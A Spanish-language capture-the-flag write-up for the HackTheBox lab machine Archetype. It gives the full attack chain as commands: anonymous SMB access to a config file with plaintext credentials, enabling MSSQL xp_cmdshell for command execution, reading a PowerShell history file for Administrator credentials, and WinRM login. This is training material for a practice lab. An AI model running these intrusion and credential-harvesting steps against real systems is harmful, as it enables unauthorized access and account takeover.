---
tags: [htb, starting-point, tier2, writeup, windows, mssql]
platform: HackTheBox
tier: Starting Point - Tier 2
maquina: Archetype
os: Windows (Server 2019)
dificultad: Very Easy
ip: 10.129.219.234
fecha: 2026-08-02
---

# Archetype — HTB Starting Point (Tier 2)

## Resumen

Máquina Windows Server que expone SMB y MSSQL Server. Un recurso SMB (`backups`) es accesible de forma **anónima** y contiene un fichero de configuración de SSIS (`prod.dtsConfig`) con credenciales en texto plano del usuario de servicio `sql_svc`. Con esas credenciales se autentica en **MSSQL Server** y, tras habilitar `xp_cmdshell`, se logra **RCE** como `sql_svc`. En el historial de PowerShell del propio usuario de servicio (`ConsoleHost_history.txt`) quedan grabadas las credenciales en texto plano del **Administrator**, reutilizadas para montar un recurso SMB. Con esas credenciales se obtiene acceso administrativo completo vía **WinRM**.

---

## 1. Reconocimiento

```bash
nmap -Pn -p- --min-rate=1000 -T4 10.129.219.234
nmap -Pn -sV -sC -p135,139,445,1433,5985,47001 10.129.219.234
```

| Puerto | Servicio | Versión |
|--------|----------|---------|
| 135/tcp | MSRPC | Microsoft Windows RPC |
| 139/tcp | NetBIOS-SSN | — |
| 445/tcp | SMB | Windows Server 2008 R2 - 2012 |
| 1433/tcp | MSSQL | Microsoft SQL Server 2017 14.0.1000.169 |
| 5985/tcp | WinRM | Microsoft HTTPAPI httpd 2.0 |
| 47001/tcp | HTTP | Microsoft HTTPAPI httpd 2.0 |

`smb2-security-mode`: firma habilitada pero no requerida. Host: **ARCHETYPE**, dominio de trabajo **Archetype**.

---

## 2. Enumeración SMB — acceso anónimo

```bash
smbclient -L //10.129.219.234/ -N
```

```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
backups         Disk
C$              Disk      Default share
IPC$            IPC       Remote IPC
```

El recurso **`backups`** permite listado y lectura sin credenciales:

```bash
smbclient //10.129.219.234/backups -N -c "ls"
```

```
prod.dtsConfig    AR    609    Mon Jan 20 12:23:02 2020
```

```bash
smbclient //10.129.219.234/backups -N -c "get prod.dtsConfig"
```

```xml
<DTSConfiguration>
  <Configuration ConfiguredType="Property" Path="\Package.Connections[Destination].Properties[ConnectionString]" ValueType="String">
    <ConfiguredValue>Data Source=.;Password=M3g4c0rp123;User ID=ARCHETYPE\sql_svc;Initial Catalog=Catalog;...</ConfiguredValue>
  </Configuration>
</DTSConfiguration>
```

**Credenciales encontradas:** `ARCHETYPE\sql_svc` / `M3g4c0rp123`

---

## 3. Explotación — MSSQL + `xp_cmdshell` → RCE

Autenticación con `mssqlclient.py` (Impacket) usando autenticación Windows:

```bash
mssqlclient.py 'ARCHETYPE/sql_svc:M3g4c0rp123@10.129.219.234' -windows-auth
```

Login válido como `ARCHETYPE\sql_svc dbo@master`. El usuario de servicio de SQL Server suele tener permisos de `sysadmin`, lo que permite habilitar `xp_cmdshell`:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

```
output
-----------------
archetype\sql_svc
```

RCE confirmada. `whoami /priv` muestra `SeImpersonatePrivilege` habilitado (vector potencial de escalada vía Potato-family en otros escenarios).

---

## 4. Flag de usuario

```sql
EXEC xp_cmdshell 'type C:\Users\sql_svc\Desktop\user.txt';
```

```
[redactado]
```

---

## 5. Post-explotación — Credenciales de Administrator en historial de PowerShell

Enumeración de artefactos típicos de PowerShell del propio usuario `sql_svc`:

```sql
EXEC xp_cmdshell 'type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt';
```

```
net.exe use T: \\Archetype\backups /user:administrator MEGACORP_4dm1n!!
exit
```

**Credenciales de Administrator en texto plano:** `administrator` / `MEGACORP_4dm1n!!`

---

## 6. Escalada de privilegios — WinRM como Administrator

Validación de credenciales:

```bash
nxc winrm 10.129.219.234 -u administrator -p 'MEGACORP_4dm1n!!'
```

```
[+] Archetype\administrator:MEGACORP_4dm1n!! (Pwn3d!)
```

Ejecución de comandos con privilegios de administrador completo vía WinRM:

```bash
nxc winrm 10.129.219.234 -u administrator -p 'MEGACORP_4dm1n!!' -x "type C:\Users\Administrator\Desktop\root.txt"
```

```
[redactado]
```

> Con las mismas credenciales también es posible obtener una consola interactiva completa vía `evil-winrm -i 10.129.219.234 -u administrator -p 'MEGACORP_4dm1n!!'`.

---

## 7. Flags


Las flags no se publican: son la prueba de resolución de la máquina y compartirlas va contra las reglas de la plataforma.


## 8. Resumen de la cadena de ataque

1. SMB anónimo → recurso `backups` → `prod.dtsConfig` con credenciales de `sql_svc` en texto plano
2. Login MSSQL (`sql_svc`) → `sp_configure xp_cmdshell` → RCE
3. Lectura de `user.txt` como `sql_svc`
4. Historial de PowerShell (`ConsoleHost_history.txt`) → credenciales de `administrator` en texto plano
5. WinRM con credenciales de Administrator → control total → `root.txt`

---

## 9. Lecciones / técnicas clave

- Los recursos SMB accesibles con sesión nula/anónima son un vector de fuga de credenciales muy común en entornos Windows mal configurados, especialmente backups y ficheros de configuración de ETL/SSIS (`.dtsConfig`).
- Las cuentas de servicio de SQL Server (`sql_svc`) suelen tener rol `sysadmin` sobre la instancia, lo que convierte cualquier fuga de sus credenciales en RCE inmediata vía `xp_cmdshell`.
- El historial de comandos de PowerShell (`ConsoleHost_history.txt`, mecanismo PSReadLine) es una fuente frecuente de credenciales en texto plano cuando un administrador ha ejecutado comandos como `net use ... /user:administrator <password>` durante tareas de mantenimiento.
- Con credenciales de Administrator válidas, WinRM (puerto 5985) ofrece una vía directa y estable de administración remota, preferible a mantener persistencia sobre `xp_cmdshell`.
